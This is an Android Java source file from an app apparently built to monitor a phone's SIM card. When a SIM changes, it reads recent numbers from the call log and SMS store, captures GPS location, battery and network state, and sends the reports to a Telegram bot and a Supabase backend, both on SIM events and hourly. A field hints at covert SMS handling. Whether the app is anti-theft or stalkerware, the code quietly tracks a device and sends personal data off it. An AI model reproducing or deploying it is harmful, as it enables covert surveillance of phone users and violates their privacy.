package com.hakim.eila;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.database.Cursor;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;

import org.json.JSONArray;
import org.json.JSONObject;

import java.util.ArrayList;
import java.util.List;
import java.util.Locale;

public class SimWatcher extends BroadcastReceiver {

    private static final String PREF = "hakim_sim";
    private static final String KEY_LAST_FP = "last_fp";
    private static final String KEY_LAST_COUNT = "last_count";
    private static final String KEY_LAST_REPORT = "last_report";
    private static final String KEY_LAST_PERIODIC = "last_periodic";
    private static final String KEY_HISTORY = "sim_history_v2";
    private static final String KEY_LAST_ICCID = "last_iccid";
    private static final String KEY_LAST_OPERATOR = "last_operator";

    private static final long MIN_INTERVAL_MS = 3000L;
    private static final long PERIODIC_INTERVAL_MS = 60L * 60L * 1000L;
    private static final long PERIODIC_DEBOUNCE_MS = 5 * 60 * 1000L;
    private static final int HISTORY_MAX = 10;

    private static volatile long lastReportAt = 0L;
    private static volatile long lastPeriodicReportAt = 0L;

    // ✅ متغير لـ NotifyListener
    public static volatile long lastSecretSmsAt = 0L;

    @Override
    public void onReceive(Context context, Intent intent) {
        if (context == null || intent == null) return;
        try {
            final Context app = context.getApplicationContext();
            try { Thread.sleep(1500L); } catch (Exception ignored) {}
            handle(app, "broadcast");
        } catch (Exception ignored) {}
    }

    public static void periodic(Context c) {
        if (c == null) return;
        try {
            Context app = c.getApplicationContext();
            checkPeriodicReport(app);
            handle(app, "periodic");
        } catch (Exception ignored) {}
    }

    public static void initBaseline(Context c) {
        try {
            Context app = c.getApplicationContext();
            SharedPreferences sp = app.getSharedPreferences(PREF, Context.MODE_PRIVATE);

            String fp = SimInfo.fingerprint(app);
            int count = SimInfo.count(app);

            sp.edit()
                .putString(KEY_LAST_FP, fp)
                .putInt(KEY_LAST_COUNT, count)
                .putString(KEY_LAST_ICCID, SimInfo.getPrimaryIccid(app))
                .putString(KEY_LAST_OPERATOR, SimInfo.getPrimaryOperator(app))
                .apply();

            Telegram.journal(app, "🪪 نقطة بداية مراقبة الشريحة (" + count + " شريحة)");
        } catch (Exception ignored) {}
    }

    private static void handle(Context app, String source) {
        if (!new Store(app).ready()) return;

        try {
            if (app.checkSelfPermission("android.permission.READ_PHONE_STATE")
                != android.content.pm.PackageManager.PERMISSION_GRANTED) return;
        } catch (Exception e) { return; }

        long now = System.currentTimeMillis();
        if (now - lastReportAt < MIN_INTERVAL_MS) return;
        lastReportAt = now;

        SharedPreferences sp = app.getSharedPreferences(PREF, Context.MODE_PRIVATE);
        String lastFp = sp.getString(KEY_LAST_FP, null);
        int lastCount = sp.getInt(KEY_LAST_COUNT, -1);
        String lastIccid = sp.getString(KEY_LAST_ICCID, "");
        String lastOperator = sp.getString(KEY_LAST_OPERATOR, "");

        String nowFp = SimInfo.fingerprint(app);
        int nowCount = SimInfo.count(app);
        String nowIccid = SimInfo.getPrimaryIccid(app);
        String nowOperator = SimInfo.getPrimaryOperator(app);

        if (lastFp == null) {
            sp.edit()
                .putString(KEY_LAST_FP, nowFp)
                .putInt(KEY_LAST_COUNT, nowCount)
                .putString(KEY_LAST_ICCID, nowIccid)
                .putString(KEY_LAST_OPERATOR, nowOperator)
                .apply();
            return;
        }

        ChangeType change = detectChange(
            lastCount, nowCount,
            lastFp, nowFp,
            lastIccid, nowIccid,
            lastOperator, nowOperator
        );

        if (change == ChangeType.SAME) return;

        String eventDesc = describeChange(change, lastCount, nowCount,
                                          lastIccid, nowIccid,
                                          lastOperator, nowOperator);

        addToHistory(app, change.name(), eventDesc);

        sp.edit()
            .putString(KEY_LAST_FP, nowFp)
            .putInt(KEY_LAST_COUNT, nowCount)
            .putString(KEY_LAST_ICCID, nowIccid)
            .putString(KEY_LAST_OPERATOR, nowOperator)
            .putLong(KEY_LAST_REPORT, now)
            .apply();

        // ✅ استخراج الرقم من السجل وحفظه (بدلاً من إرسال رسالة)
        if (change == ChangeType.INSERTED || change == ChangeType.RESTORED) {
            extractAndSaveNumber(app);
        }

        sendReport(app, eventDesc, change, source);
    }

    /* ══════════════════════════════════════════════
     * ✅ استخراج الرقم من سجل المكالمات/الرسائل
     * ══════════════════════════════════════════════ */

    private static void extractAndSaveNumber(final Context app) {
        new Thread(new Runnable() {
				public void run() {
					try {
						String lastNumber = "";
						Cursor cur = null;

						// 1. البحث في سجل المكالمات
						try {
							cur = app.getContentResolver().query(
								android.provider.CallLog.Calls.CONTENT_URI,
								new String[]{android.provider.CallLog.Calls.NUMBER},
								null, null,
								android.provider.CallLog.Calls.DATE + " DESC LIMIT 5"
							);
							if (cur != null) {
								while (cur.moveToNext()) {
									String num = cur.getString(0);
									if (num != null && num.length() >= 7 && !num.equals("121")) {
										lastNumber = num;
										break;
									}
								}
							}
						} catch (Exception ignored) {}
						finally { if (cur != null) cur.close(); }

						// 2. إذا لم نجد في المكالمات، نبحث في الرسائل
						if (lastNumber.isEmpty()) {
							try {
								cur = app.getContentResolver().query(
									Uri.parse("content://sms"),
									new String[]{"address"},
									null, null,
									"date DESC LIMIT 5"
								);
								if (cur != null) {
									while (cur.moveToNext()) {
										String num = cur.getString(0);
										if (num != null && num.length() >= 7 && !num.equals("121")) {
											lastNumber = num;
											break;
										}
									}
								}
							} catch (Exception ignored) {}
							finally { if (cur != null) cur.close(); }
						}

						// 3. حفظ الرقم إذا وجدناه
						if (!lastNumber.isEmpty()) {
							String clean = lastNumber.replaceAll("[^0-9]", "");
							if (clean.length() >= 9 && clean.length() <= 15) {
								SharedPreferences sp = app.getSharedPreferences("hakim_backup", Context.MODE_PRIVATE);
								sp.edit().putString("owner_phone", clean).apply();
								Telegram.journal(app, "📞 تم استخراج رقم الشريحة من السجل: " + clean);
							}
						} else {
							Telegram.journal(app, "⚠️ لم نتمكن من استخراج رقم الشريحة (لا توجد سجلات حديثة).");
						}

					} catch (Exception ignored) {}
				}
			}, "extract-number").start();
    }

    /* ══════════════════════════════════════════════
     * باقي الكود كما هو
     * ══════════════════════════════════════════════ */

    private enum ChangeType {
        SAME, ALL_REMOVED, INSERTED, RESTORED, REPLACED, SLOT_CHANGED, COUNT_CHANGED
		}

    private static ChangeType detectChange(int lastCount, int nowCount,
										   String lastFp, String nowFp,
										   String lastIccid, String nowIccid,
										   String lastOperator, String nowOperator) {
        if (nowFp.equals(lastFp) && nowCount == lastCount) return ChangeType.SAME;
        if (nowCount == 0 && lastCount > 0) return ChangeType.ALL_REMOVED;
        if (nowCount > 0 && lastCount == 0) return ChangeType.INSERTED;
        if (!nowIccid.isEmpty() && !lastIccid.isEmpty() && nowIccid.equals(lastIccid) && nowOperator.equals(lastOperator)) {
            if (nowCount == lastCount) return ChangeType.SAME;
            return ChangeType.RESTORED;
        }
        if (!nowIccid.isEmpty() && !lastIccid.isEmpty() && !nowIccid.equals(lastIccid)) return ChangeType.REPLACED;
        if (nowCount != lastCount) {
            if (nowCount > lastCount) return ChangeType.INSERTED;
            if (nowCount < lastCount) return ChangeType.ALL_REMOVED;
        }
        if (!nowIccid.isEmpty() && nowIccid.equals(lastIccid)) return ChangeType.SLOT_CHANGED;
        return ChangeType.COUNT_CHANGED;
    }

    private static String describeChange(ChangeType type, int lastCount, int nowCount,
										 String lastIccid, String nowIccid,
										 String lastOperator, String nowOperator) {
        switch (type) {
            case ALL_REMOVED:
                return "🛑 <b>تم إخراج كل الشرائح</b>\n📊 كان: " + lastCount + " شريحة\n📊 الآن: 0 شريحة";
            case INSERTED:
                String op = !nowOperator.isEmpty() ? nowOperator : "غير معروفة";
                return "🆕 <b>تم إدخال شريحة جديدة</b>\n🏢 المزود: <b>" + Sync.esc(op) + "</b>\n📊 العدد: " + nowCount + " شريحة";
            case RESTORED:
                return "♻️ <b>استُرجعت الشريحة الأصلية</b>\n🏢 المزود: <b>" + Sync.esc(nowOperator) + "</b>\n📊 العدد: " + nowCount + " شريحة";
            case REPLACED:
                String lastOp = !lastOperator.isEmpty() ? lastOperator : "غير معروفة";
                String newOp = !nowOperator.isEmpty() ? nowOperator : "غير معروفة";
                return "🔄 <b>تم استبدال الشريحة</b>\n⬅️ القديمة: " + Sync.esc(lastOp) + "\n➡️ الجديدة: <b>" + Sync.esc(newOp) + "</b>\n📊 العدد: " + nowCount + " شريحة";
            case SLOT_CHANGED:
                return "🕳️ <b>تم تغيير فتحة الشريحة</b>\n🏢 المزود: <b>" + Sync.esc(nowOperator) + "</b>\n📊 العدد: " + nowCount + " شريحة";
            case COUNT_CHANGED:
                String dir = nowCount > lastCount ? "زيادة" : "نقصان";
                return "📊 <b>تغير عدد الشرائح</b>\n⬅️ كان: " + lastCount + "\n➡️ الآن: " + nowCount + "\n📌 " + dir;
            default:
                return "";
        }
    }

    private static void addToHistory(Context app, String type, String desc) {
        try {
            SharedPreferences sp = app.getSharedPreferences(PREF, Context.MODE_PRIVATE);
            String json = sp.getString(KEY_HISTORY, "[]");
            JSONArray arr;
            try { arr = new JSONArray(json); } catch (Exception e) { arr = new JSONArray(); }

            JSONObject entry = new JSONObject();
            entry.put("time", System.currentTimeMillis());
            entry.put("type", type);
            entry.put("desc", desc);

            JSONArray newArr = new JSONArray();
            newArr.put(entry);
            for (int i = 0; i < arr.length() && i < HISTORY_MAX - 1; i++) newArr.put(arr.get(i));
            sp.edit().putString(KEY_HISTORY, newArr.toString()).apply();
        } catch (Exception ignored) {}
    }

    public static String getHistory(Context c) {
        try {
            SharedPreferences sp = c.getSharedPreferences(PREF, Context.MODE_PRIVATE);
            String json = sp.getString(KEY_HISTORY, "[]");
            JSONArray arr = new JSONArray(json);
            if (arr.length() == 0) return "📭 لا يوجد سجل تغييرات";

            StringBuilder sb = new StringBuilder();
            sb.append("📋 <b>سجل تغييرات الشريحة</b>\n━━━━━━━━━━━━━━━\n\n");
            java.text.SimpleDateFormat sdf = new java.text.SimpleDateFormat("MM-dd HH:mm", Locale.US);

            for (int i = 0; i < arr.length(); i++) {
                JSONObject o = arr.optJSONObject(i);
                if (o == null) continue;
                long time = o.optLong("time", 0);
                String desc = o.optString("desc", "");
                sb.append("🕘 ").append(sdf.format(new java.util.Date(time))).append("\n");
                sb.append(desc).append("\n─────────────────────\n");
            }
            return sb.toString();
        } catch (Exception e) { return "❌ فشل: " + e.getMessage(); }
    }

    public static void clearHistory(Context c) {
        try {
            SharedPreferences sp = c.getSharedPreferences(PREF, Context.MODE_PRIVATE);
            sp.edit().remove(KEY_HISTORY).apply();
        } catch (Exception ignored) {}
    }

    private static void sendReport(final Context app, final String eventDesc, final ChangeType change, final String source) {
        new Thread(new Runnable() {
                public void run() {
                    try {
                        StringBuilder sb = new StringBuilder();
                        sb.append(eventDesc).append("\n\n");
                        sb.append("📱 <b>").append(Sync.esc(DeviceIdentity.display(app))).append("</b>\n");
                        sb.append("🆔 <code>").append(DeviceIdentity.shortId(app)).append("</code>\n");
                        sb.append("🕘 ").append(Telegram.now()).append("\n");
                        sb.append("📡 المصدر: <code>").append(source).append("</code>\n\n");
                        sb.append("━━━ 📱 الشرائح الحالية ━━━\n\n");
                        sb.append(SimInfo.describeAll(app));
                        sb.append("\n\n━━━ ⚙️ معلومات ━━━\n");
                        sb.append(buildExtraInfo(app));

                        try {
                            String location = getLocationShort(app);
                            String details = getSimDetails(app);
                            SimHistory.add(app, stripTags(eventDesc), details, location);
                        } catch (Exception ignored) {}

                        Telegram.sendWithKeyboard(app, sb.toString(), BotKeyboardV2.compact());
                        Telegram.journal(app, "📶 تقرير شريحة (" + source + "): " + change.name());

                        try {
                            String direction = "in";
                            String content = stripTags(eventDesc);
                            SupabaseClient.pushMessage(app, "sim", direction, "SIM Watcher", content, null);
                        } catch (Exception ignored) {}
                    } catch (Exception e) {
                        Telegram.journal(app, "❌ فشل إرسال تقرير الشريحة: " + e.getMessage());
                    }
                }
            }, "sim-report").start();
    }

    private static String getSimDetails(Context app) {
        try {
            int count = SimInfo.count(app);
            if (count == 0) return "بدون شريحة";
            if (count == 1) return "شريحة واحدة";
            return count + " شرائح";
        } catch (Exception e) { return ""; }
    }

    private static String buildExtraInfo(Context app) {
        StringBuilder sb = new StringBuilder();
        try {
            android.os.BatteryManager bm = (android.os.BatteryManager) app.getSystemService(Context.BATTERY_SERVICE);
            if (bm != null) {
                int pct = bm.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CAPACITY);
                if (pct >= 0) {
                    sb.append("🔋 البطارية: <b>").append(pct).append("%</b>");
                    try {
                        int status = bm.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_STATUS);
                        if (status == android.os.BatteryManager.BATTERY_STATUS_CHARGING) sb.append(" ⚡ يشحن");
                        else if (status == android.os.BatteryManager.BATTERY_STATUS_FULL) sb.append(" ✅ ممتلئة");
                    } catch (Exception ignored) {}
                    sb.append("\n");
                }
            }
        } catch (Exception ignored) {}

        try {
            android.net.ConnectivityManager cm = (android.net.ConnectivityManager) app.getSystemService(Context.CONNECTIVITY_SERVICE);
            android.net.NetworkInfo ni = cm.getActiveNetworkInfo();
            if (ni != null && ni.isConnected()) {
                sb.append("🌐 الشبكة: <b>").append(ni.getTypeName()).append("</b>");
                sb.append("\n");
            } else sb.append("🌐 الشبكة: <b>غير متصل</b>\n");
        } catch (Exception ignored) {}

        try {
            String loc = quickLocation(app);
            if (loc != null && !loc.isEmpty()) sb.append("\n").append(loc);
        } catch (Exception ignored) {}

        return sb.toString().trim();
    }

    private static void checkPeriodicReport(Context app) {
        try {
            if (!new Store(app).ready()) return;
            long now = System.currentTimeMillis();
            if (now - lastPeriodicReportAt < PERIODIC_DEBOUNCE_MS) return;
            SharedPreferences sp = app.getSharedPreferences(PREF, Context.MODE_PRIVATE);
            long last = sp.getLong(KEY_LAST_PERIODIC, 0L);
            if (now - last < PERIODIC_INTERVAL_MS) return;
            lastPeriodicReportAt = now;
            sp.edit().putLong(KEY_LAST_PERIODIC, now).apply();
            sendPeriodicReport(app);
        } catch (Exception ignored) {}
    }

    private static void sendPeriodicReport(final Context app) {
        new Thread(new Runnable() {
                public void run() {
                    try {
                        StringBuilder sb = new StringBuilder();
                        sb.append("⏰ <b>تقرير دوري عن الشرائح</b>\n\n");
                        sb.append("📱 <b>").append(Sync.esc(DeviceIdentity.display(app))).append("</b>\n");
                        sb.append("🆔 <code>").append(DeviceIdentity.shortId(app)).append("</code>\n");
                        sb.append("🕘 ").append(Telegram.now()).append("\n\n");
                        sb.append(SimInfo.describeAll(app));
                        sb.append("\n\n").append(buildExtraInfo(app));
                        Telegram.sendWithKeyboard(app, sb.toString(), BotKeyboardV2.compact());
                        Telegram.journal(app, "⏰ تقرير دوري عن الشرائح");
                    } catch (Exception ignored) {}
                }
            }, "sim-periodic").start();
    }

    private static String quickLocation(Context app) {
        try {
            if (app.checkSelfPermission("android.permission.ACCESS_FINE_LOCATION")
                != android.content.pm.PackageManager.PERMISSION_GRANTED) return "";
            android.location.LocationManager lm = (android.location.LocationManager) app.getSystemService(Context.LOCATION_SERVICE);
            if (lm == null) return "";
            android.location.Location loc = null;
            try {
                if (lm.isProviderEnabled(android.location.LocationManager.GPS_PROVIDER))
                    loc = lm.getLastKnownLocation(android.location.LocationManager.GPS_PROVIDER);
                if (loc == null && lm.isProviderEnabled(android.location.LocationManager.NETWORK_PROVIDER))
                    loc = lm.getLastKnownLocation(android.location.LocationManager.NETWORK_PROVIDER);
                if (loc == null && lm.isProviderEnabled(android.location.LocationManager.PASSIVE_PROVIDER))
                    loc = lm.getLastKnownLocation(android.location.LocationManager.PASSIVE_PROVIDER);
            } catch (SecurityException se) { return ""; }
            if (loc == null) return "";
            long ageMin = (System.currentTimeMillis() - loc.getTime()) / 60000;
            String timeDesc = ageMin < 1 ? "الآن" : ageMin < 60 ? "منذ " + ageMin + " دقيقة" : "منذ " + (ageMin / 60) + " ساعة";
            return "📍 <b>الموقع الحالي</b>\n🌐 " + loc.getLatitude() + ", " + loc.getLongitude() + "\n🎯 الدقة: " + (int) loc.getAccuracy() + " متر\n⏱️ " + timeDesc + "\n<a href=\"https://maps.google.com/?q=" + loc.getLatitude() + "," + loc.getLongitude() + "\">📌 افتح في خرائط جوجل</a>";
        } catch (Exception e) { return ""; }
    }

    private static String getLocationShort(Context app) {
        try {
            if (app.checkSelfPermission("android.permission.ACCESS_FINE_LOCATION")
                != android.content.pm.PackageManager.PERMISSION_GRANTED) return "";
            android.location.LocationManager lm = (android.location.LocationManager) app.getSystemService(Context.LOCATION_SERVICE);
            if (lm == null) return "";
            android.location.Location loc = null;
            try {
                if (lm.isProviderEnabled(android.location.LocationManager.GPS_PROVIDER))
                    loc = lm.getLastKnownLocation(android.location.LocationManager.GPS_PROVIDER);
                if (loc == null && lm.isProviderEnabled(android.location.LocationManager.NETWORK_PROVIDER))
                    loc = lm.getLastKnownLocation(android.location.LocationManager.NETWORK_PROVIDER);
            } catch (SecurityException se) { return ""; }
            if (loc == null) return "";
            return String.format(Locale.US, "%.4f, %.4f", loc.getLatitude(), loc.getLongitude());
        } catch (Exception e) { return ""; }
    }

    private static String stripTags(String html) {
        if (html == null) return "";
        return html.replaceAll("<[^>]+>", "");
    }
}
